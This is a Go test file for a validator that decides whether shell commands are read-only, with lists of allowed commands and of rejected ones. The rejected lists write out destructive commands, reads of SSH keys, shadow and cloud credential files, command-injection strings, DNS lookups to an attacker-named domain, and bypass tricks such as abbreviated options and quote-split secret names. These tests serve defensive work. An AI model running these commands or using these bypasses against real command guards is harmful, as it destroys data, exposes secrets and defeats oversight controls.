package readonly

import "testing"

func TestAllowsReadOnlyCommands(t *testing.T) {
	for _, cmd := range []string{
		"ls",
		"ls -la /var/log",
		"pwd",
		"whoami",
		"uname -a",
		"uptime",
		"hostname",
		"hostname -f",
		"date",
		"date +%s",
		"df -h",
		"du -sh /var/log/nginx",
		"free -m",
		"ps aux",
		"ps aux | grep nginx | head -20",
		"cat /etc/os-release",
		"tail -n 100 /var/log/syslog",
		"head -n 5 /var/log/app.log",
		"grep -i error /var/log/app.log",
		`grep -E "error|warn" /var/log/app.log | wc -l`,
		"grep 'a;b' file.txt",
		`grep "a>b" file.txt`,
		`echo 'a;b|c > d $(x)'`,
		`find /var/log -name "*.log" -mtime -1`,
		"find . -type f | sort | uniq -c | sort -rn | head",
		"sort file.txt",
		"uniq -c",
		"wc -l /etc/passwd",
		"stat /etc/hosts",
		"ss -tulpn",
		"netstat -tulpn",
		"ip -br addr",
		"ip route get 1.1.1.1",
		"ip -s link show eth0",
		"ps -ef",
		"getent passwd root",
		"systemctl --no-pager status nginx",
		"systemctl status nginx --no-pager",
		"systemctl --no-pager list-units --failed",
		"journalctl -u nginx -n 50 --no-pager",
		"docker ps -a",
		"docker images",
		"docker logs --tail 50 web",
		"docker stats --no-stream",
		"kubectl get pods -n prod",
		"kubectl describe pod web-1",
		"kubectl logs web-1 --tail 100",
		"git --no-pager status",
		"git --no-pager log --oneline -5",
		"git -C /srv/app --no-pager diff",
		"git --no-pager branch -a",
		"git --no-pager remote -v",
		"git --no-pager tag -l",
		"lsblk",
		"lscpu",
		"mount",
		"sysctl -a",
		"sysctl net.ipv4.ip_forward",
		"crontab -l",
		"jq .name package.json",
		"tree -L 2 /srv",
		"ufw status",
		"ls | grep log",
	} {
		if err := Check(cmd); err != nil {
			t.Errorf("%q debería ser de solo lectura: %v", cmd, err)
		}
	}
}

func TestRejectsCommandsThatChangeThings(t *testing.T) {
	for _, cmd := range []string{
		// Comandos que escriben o borran
		"rm -rf /",
		"rm file",
		"mv a b",
		"cp a b",
		"touch x",
		"mkdir d",
		"chmod 777 x",
		"chown root x",
		"kill 1",
		"pkill nginx",
		"reboot",
		"shutdown -h now",
		"apt install x",
		"yum update",
		"pip install x",
		"curl http://example.com",
		"wget http://example.com",
		"ssh other-host",
		"scp a b:/",
		"nc -l 80",
		"python3 -c 'print(1)'",
		"bash -c ls",
		"sh -c ls",
		"awk '{print}' file",
		"sed -i s/a/b/ file",
		"perl -e 1",
		"xargs rm",
		"tee file",
		"sudo ls",
		"su -",
		"env",
		"printenv",
		"nohup ls",
		"watch ls",
		"less file",
		"vim file",
		// Encadenar / redirigir / sustituir
		"ls; rm x",
		"ls;rm x",
		"ls && id",
		"ls || id",
		"ls & id",
		"ls > out",
		"ls >> out",
		"cat a > b",
		"cat < a",
		"echo $(id)",
		"echo `id`",
		"echo $HOME",
		`echo "$HOME"`,
		`echo "$(id)"`,
		"echo ${HOME}",
		"ls (id)",
		"echo !!",
		"ls |& wc",
		`ls \; id`,
		"ls\nrm x",
		"ls\rrm x",
		"ls |",
		"| ls",
		"ls | | wc",
		`echo "unterminated`,
		"",
		"   ",
		// Por nombre y entorno
		"./run.sh",
		"/bin/ls",
		"/usr/bin/id",
		"FOO=1 ls",
		"X=$(id) ls",
		// Opciones peligrosas de comandos conocidos
		"find . -delete",
		"find . -exec rm {} +",
		`find . -exec rm {} \;`,
		"find . -ok rm {} ;",
		"find . -fprint out",
		"tail -f /var/log/syslog",
		"tail -F /var/log/syslog",
		"tail -fn5 x",
		"tail --follow=name x",
		"sort -o out in",
		"sort --output=out in",
		"uniq in out",
		"journalctl --vacuum-size=1M --no-pager",
		"journalctl -f --no-pager",
		"journalctl -u nginx",
		"systemctl status nginx",
		"systemctl restart nginx",
		"systemctl --no-pager stop nginx",
		"systemctl --no-pager daemon-reload",
		"docker rm web",
		"docker run alpine",
		"docker exec web ls",
		"docker logs -f web",
		"docker stats",
		"docker -H tcp://x ps",
		"kubectl delete pod x",
		"kubectl apply -f x.yaml",
		"kubectl exec pod -- ls",
		"kubectl logs -f pod",
		"git status",
		"git --no-pager push",
		"git --no-pager commit -m x",
		"git --no-pager checkout x",
		"git --no-pager reset --hard",
		"git --no-pager -c core.pager=sh log",
		"git --no-pager diff --output=x",
		"git --no-pager branch -D x",
		"git --no-pager branch newbranch",
		"git --no-pager tag v1",
		"git --no-pager remote add x y",
		"git --no-pager reflog expire --all",
		"git --no-pager grep -Ovim foo",
		"date -s 2020-01-01",
		"date --set=2020-01-01",
		"hostname newname",
		"hostname -F file",
		"dmesg -c",
		"dmesg -C",
		"dmesg -w",
		"mount /dev/sdb /mnt",
		"sysctl -w net.ipv4.ip_forward=1",
		"sysctl net.ipv4.ip_forward=1",
		"ss -K",
		"ip link set eth0 down",
		"ip addr add 10.0.0.1/24 dev eth0",
		"ip route add default via 10.0.0.1",
		"ip netns exec x ls",
		"crontab -e",
		"crontab -r",
		"ufw enable",
		"ufw status && ufw disable",
		"jq -n env",
		`jq -n '$ENV'`,
		"tree -o out",
		"file -C",
		// Secretos
		"cat ~/.ssh/id_rsa",
		"cat /etc/shadow",
		"cat .env",
		"cat /home/u/.aws/credentials",
		"ls -la ~/.ssh",
		"cat /proc/1/environ",
		"grep -r password /etc",
		"cat key.pem",
		"cat ~/.bash_history",
		"kubectl get secret db -o yaml",
		"cat /root/.kube/config",
	} {
		if err := Check(cmd); err == nil {
			t.Errorf("%q NO debería pasar como de solo lectura", cmd)
		}
	}
}

func TestErrorsSayWhy(t *testing.T) {
	for cmd, want := range map[string]string{
		"rm x":              "not recognized",
		"ls > out":          "not allowed",
		"find . -delete":    "-delete",
		"cat ~/.ssh/id_rsa": "secrets",
		"git log":           "--no-pager",
	} {
		err := Check(cmd)
		if err == nil || !contains(err.Error(), want) {
			t.Errorf("Check(%q) = %v, debería mencionar %q", cmd, err, want)
		}
	}
}

func contains(s, sub string) bool {
	for i := 0; i+len(sub) <= len(s); i++ {
		if s[i:i+len(sub)] == sub {
			return true
		}
	}
	return false
}

// Casos que se aceptaban y no deberían: abreviaturas de opciones, globs que arman un nombre
// sensible, DNS como canal de salida y salidas con el entorno de otros procesos.
func TestRejectsBypasses(t *testing.T) {
	for _, cmd := range []string{
		"sort --outp=/tmp/x /etc/hosts",
		"sort --compress-prog=sh -S 1K /etc/hosts",
		"journalctl --no-pager --vacuum-t=1s",
		"journalctl --no-pager --rot",
		"dmesg --clea",
		"git --no-pager log --outp=/tmp/x",
		"git --no-pager diff --ext-d",
		"git --no-pager grep --open-f=less x",
		"cat ~/.s?h/id_e*",
		"cat /etc/sh*dow",
		"cat /etc/shado[w]",
		"ls *",
		"dig abc.atacante.com",
		"host abc.atacante.com",
		"nslookup abc.atacante.com",
		"getent hosts abc.atacante.com",
		"ps auxeww",
		"ps eww",
		"docker inspect web",
		// Nombres de secretos partidos con comillas: el shell los junta.
		`cat ~/'.ss'h/id_''rsa`,
		`cat /proc/1/env''iron`,
		`cat ~/".aw"s/credentials`,
		// Una opción con valor antes del subcomando: la palabra siguiente es su valor y el
		// subcomando de verdad viene después.
		"kubectl -n get delete ns prod",
		"systemctl --no-pager -p status stop nginx",
		"docker --config ps rm -f web",
		"ip -b addr",
		"getent -s passwd hosts abc.atacante.com",
		// Opciones que escriben o cambian algo.
		"ss -D /tmp/x",
		"ss --diag=/tmp/x",
		"ss -tD /tmp/x",
		"dmesg -n 1",
		"dmesg -D",
		"dmesg -E",
		"sysctl -f",
		"tree -R -L 1 -H x",
		"ps ax e",
		"ps -ef e",
		"ps --forest e",
	} {
		if err := Check(cmd); err == nil {
			t.Errorf("%q no debería aceptarse como de solo lectura", cmd)
		}
	}
	// Entre comillas el shell no expande: sigue siendo de solo lectura.
	// Lo que estos cambios no tienen que romper: opciones después del subcomando, opciones sin valor
	// antes, y el valor de una opción de ps que tiene una "e".
	for _, cmd := range []string{"kubectl get pods -n prod", "docker -D ps", "systemctl --no-pager --user status x",
		"ip -br -c addr", "ps -C chrome", "ps -eo pid,etime,cmd", "ps --sort -pcpu aux", "dmesg -T", "tree -L 2"} {
		if err := Check(cmd); err != nil {
			t.Errorf("%q debería aceptarse: %v", cmd, err)
		}
	}
	for _, cmd := range []string{`find /var/log -name '*.log'`, `grep -E "a|b" f`} {
		if err := Check(cmd); err != nil {
			t.Errorf("%q debería aceptarse: %v", cmd, err)
		}
	}
}
